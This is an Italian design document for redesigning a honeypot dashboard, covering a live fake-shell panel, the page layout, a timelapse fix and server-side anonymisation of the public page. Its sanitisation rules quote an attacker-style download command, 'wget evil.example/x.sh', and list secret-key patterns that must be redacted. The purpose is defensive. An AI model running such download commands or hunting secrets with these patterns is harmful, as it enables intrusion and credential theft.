# Rifacimento estetico della dashboard — design

Data: 2026-12-14 · Stato: in attesa di approvazione · Rilascio previsto: v1.8.0

## Perché

La dashboard funziona ma non rende: il globo è piccolo e quasi spento quando non arrivano attacchi, i contatori a zero sembrano rotti, la pagina è lunga circa 8.300 px con il gioco (livelli, achievement) prima delle informazioni sugli attacchi, e il bestiario è un muro di "???". In più il timelapse sembra non partire. La pagina va resa più bella e più leggibile per due usi, entrambi voluti dall'utente:

- **l'utente che la apre per controllare** cosa sta succedendo;
- **l'utente che la mostra ad altri**: la pagina pubblica anonimizzata e il video del timelapse da condividere.

## Obiettivi

1. **In alto, globo + attacco in corso** (direzione "B" scelta dall'utente fra tre bozze): globo a sinistra, più grande di oggi; a destra, al posto dei quattro riquadri con i numeri, un pannello con la fake shell.
2. **Il pannello a destra ha tre stati:**
   - *qualcuno è dentro*: terminale in tempo reale (IP, paese, specie, numero di comandi, durata, comandi con le risposte, cursore sulla riga che arriva); in fondo una riga di numeri (vedi "I contatori");
   - *nessuno è dentro*: rigioca l'ultima sessione riga per riga come se fosse scritta in quel momento, con "quanto tempo fa" e se l'IP è stato bannato; quando entra qualcuno il pannello passa a LIVE con un lampo rosso;
   - *pagina pubblica*: stesso pannello, in diretta, **anonimizzato dal server** (vedi Vincoli).
3. **Nuovo ordine della pagina**, senza togliere niente (approvato dall'utente):
   1. *Cosa succede adesso*: globo + pannello; sotto, Event feed affiancato a "Da dove arrivano".
   2. *Le trappole*: decoy e trappole AI in una griglia sola, attive in alto; "La trappola in tre fasi" diventa una barra sottile sotto la griglia.
   3. *Chi sono*: famiglie di botnet; bestiario + trofei (solo le specie trovate, le altre come contatore, es. "18 specie ancora da trovare"); wall of shame e boss fight affiancati.
   4. *Il gioco*: livello, XP e sfide in una fascia compatta; achievement, ranghi e sblocchi chiusi, si aprono con un clic.
   5. *Archivio*: report settimanali; "Carica i tuoi eventi (JSON)" solo in modalità demo.
   La sezione "Fake shell" separata sparisce: il suo contenuto è il pannello in alto. I replay delle boss fight si aprono nel pannello in alto (che va in vista con lo scroll).
4. **Timelapse corretto**: oggi rigioca sempre 7 giorni in 30 s, ma i dati sul server partono da poche ore fa, quindi tutti gli eventi cadono nell'ultimo mezzo secondo e il globo sembra fermo; inoltre disegna al massimo 25 archi per fotogramma e salta gli altri. Deve partire dal primo evento registrato (`from = max(ora − 7 giorni, primo evento)`), distribuire gli archi su tutta la durata senza scartarne, e tenere l'ultimo fotogramma circa 1,5 s prima di chiudersi. Vale anche per "Record video".
5. **Ritocchi decisi da Claude** (presentati all'utente, non contestati):
   - globo più grande, rotazione lenta continua; quando non succede niente ripassa debolmente gli archi dell'ultima ora, così non è mai spento;
   - i numeri che cambiano salgono con un breve conteggio; uno zero diventa una frase tranquilla (es. "nessun bot nel tarpit adesso") invece di un grande 0;
   - quando entra qualcuno nella fake shell: bordo rosso che pulsa una volta e titolo della scheda che cambia (es. "● LIVE · ATLAS//ICE"), anche se la scheda è in secondo piano;
   - con `prefers-reduced-motion`: niente lampi, conteggi, rotazione né replay animato (il replay compare già scritto).

## Decisioni prese dopo la revisione (scelte di Claude, l'utente può correggerle)

- **I contatori.** Niente nuovi contatori giornalieri nel brain: si usano quelli che ci sono. I cinque totali di oggi (bot nel tarpit adesso, tempo sprecato, IP bannati, sessioni nella fake shell, segnalazioni alla community) vanno in una striscia sottile sotto il globo, nella colonna di sinistra, con il conteggio animato e le frasi tranquille al posto degli zeri. Il fondo del pannello a destra ripete i tre più parlanti (bannati, sessioni, tempo sprecato), uguali in tutti e tre gli stati. Nelle bozze c'era "attacchi oggi": è sostituito da questi totali.
- **Comandi singoli (`ssh host 'cmd'`).** Contano come "qualcuno è dentro": compaiono nel pannello come oggi nella vista live. Il lampo rosso e il cambio del titolo della scheda scattano però una sola volta per IP, alla sua prima comparsa, e al massimo una volta ogni 60 secondi in tutto, così il pannello non lampeggia di continuo.
- **Timelapse.** Il tempo sullo schermo scorre in modo proporzionale al tempo reale (la data avanza a passo costante), dall'inizio dei dati alla fine. Nessun evento viene scartato: se in un fotogramma ne cadono troppi, quelli in eccesso partono nei fotogrammi successivi. Le scritte dicono l'intervallo vero ("replaying the last 5 hours", "One day of attacks…", "One week of attacks…") invece di "7 days" fisso.
- **Pagina pubblica.** Le boss fight restano private come oggi. I visitatori della pagina pubblica vedono il lampo e il cambio di titolo come il proprietario, con le stesse regole.

## Non obiettivi

- Nuove funzioni delle trappole o nuovi dati: si mostra meglio quello che c'è.
- Cambiare palette, caratteri o stile cyberpunk: restano quelli di oggi (Chakra Petch, JetBrains Mono, rosa `#ff2a5f`, ciano `#18f0ff`, giallo, viola).
- Rifare la pagina con un framework o una fase di build.
- Cambiare dossier, Full log, Settings: restano come sono (solo il loro posto nella pagina, dove serve).

## Anti-obiettivi (sarebbe un fallimento anche se funziona)

- La pagina pubblica mostra un IP intero, un link o un dominio da cui i bot scaricano malware, un'email, una chiave (canary token compresi) o il sito su cui è caduta un'esca.
- Il pannello in alto distrae chi controlla: lampi continui, movimento che non si ferma con "riduci movimento", testo che salta.
- Qualcosa che oggi si trova non si trova più (sezione sparita invece che spostata o chiusa).
- La pagina diventa lenta: il globo deve restare fluido su un portatile anche con il pannello animato.

## Vincoli

- **Un file solo**: tutto resta in `brain/public/index.html`, incorporato nel brain con `//go:embed`; niente librerie esterne nuove.
- **Anonimizzazione nel server, mai nel browser.** La pagina pubblica deve ricevere dati già puliti: l'IP intero non deve mai arrivare al browser di un visitatore. Il brain oggi manda le sessioni live solo allo stream privato (il tipo SSE `live` non ha versione pubblica in `send`) e lo stato pubblico non include `live`, `replay` né `replayInfo`. Serve una vista pubblica che, per ogni sessione e per l'ultimo replay:
  - accorci l'IP con `maskIP` (es. `198.51.x.x`);
  - passi comandi e risposte per `sanitize` (URL → `[link]`, IPv4 accorciati) e per la sostituzione delle email già usata da `publicEvent`;
  - nasconda anche i nomi di host nudi dopo `wget`, `curl`, `tftp`, `ftpget` (es. `wget evil.example/x.sh`), che `reURL` oggi non prende;
  - nasconda le stringhe con forma di chiave (`AKIA…` di 20 caratteri, `sk-…`, `ghp_…`, segreti AWS da 40 caratteri): se una risposta mostrasse la chiave canary, i visitatori della pagina pubblica farebbero scattare allarmi veri;
  - accorci comandi e risposte (come `cut`) per non pubblicare payload interi;
  - tolga il client SSH solo se identifica qualcosa di specifico (decisione lasciata al builder; il client generico tipo `SSH-2.0-Go` può restare).
  La vista va mandata allo stream pubblico (`publicClients`) con lo stesso ritmo di quello privato, e inclusa nello stato pubblico.
- **Prestazioni dello stream pubblico**: oggi fino a 300 client pubblici. Gli aggiornamenti `live` vanno limitati (per esempio non più di uno al secondo verso il pubblico) per non moltiplicare il traffico.
- **Accessibilità**: contrasti come oggi, focus visibili, il pannello live non deve rubare il focus; il titolo della scheda cambia solo quando entra una nuova sessione.
- **Lingua**: l'interfaccia resta in inglese come oggi (etichette, testi); codice e commenti in inglese; commit e PR in inglese.
- **Repo pubblico**: nessun dato raccolto (IP, comandi veri, report) nei test o nelle bozze committate; negli esempi usare gli indirizzi di documentazione (198.51.100.0/24, 203.0.113.0/24).

## Approcci considerati

1. **Rifare la pagina dentro `index.html` (scelto).** Si riorganizzano le sezioni e si aggiunge il pannello nel file che c'è; il brain cambia solo per la vista pubblica anonimizzata e per i dati del timelapse. Conserva globo, dossier, log e impostazioni che funzionano; nessuna build.
2. **Riscrivere con un framework** (Svelte, React…): componenti più ordinati, ma introduce build e dipendenze nel binario, e costringe a riscrivere tutto. Scartato.
3. **Due pagine separate, privata e pubblica**: più semplice tenerle diverse, ma raddoppia il codice da mantenere e oggi la pagina pubblica è la stessa con `PUBLIC=true`. Scartato.

L'utente ha scelto la direzione B (fra A "sala controllo", B "globo + attacco in corso", C "cinematico"), il pannello pubblico con la shell anonimizzata (invece dei soli numeri) e il nuovo ordine della pagina. L'approccio 1 è stato presentato come l'unico sensato e accettato.

## Cosa resta al builder

- Misure esatte, spaziature, breakpoint (sotto ~820 px il pannello va sotto il globo).
- Come chiudere/aprire le sezioni del gioco (es. `<details>` stilizzati), purché lo stato aperto/chiuso sia ricordato in `localStorage` come le altre preferenze.
- La forma esatta della vista pubblica nel brain (nuove funzioni in `live.go`/`extras.go`), purché i dati sensibili non lascino il server.
- Velocità del replay (indicativamente 30–60 caratteri al secondo, pausa fra un comando e il successivo).
- Quale sessione mostrare se più persone sono dentro insieme: le schede (tab) che esistono oggi nella vista live restano.
- Come distribuire gli archi del timelapse quando gli eventi sono migliaia (es. limite di archi vivi sul globo più alto durante il timelapse, oggi `arcCap=150`).

## Verifiche attese

- Test Go per la vista pubblica: IP accorciato, URL e host dopo `wget/curl/tftp` nascosti, chiavi nascoste, email nascoste, nessun `live` né `replay` grezzo nello stato o nello stream pubblico.
- Test Go per i dati del timelapse (inizio dal primo evento).
- Prova nel browser con un brain locale e dati simulati: i tre stati del pannello, il passaggio a LIVE con lampo, la pagina pubblica, "riduci movimento", larghezza mobile, timelapse dall'inizio alla fine, video registrato.
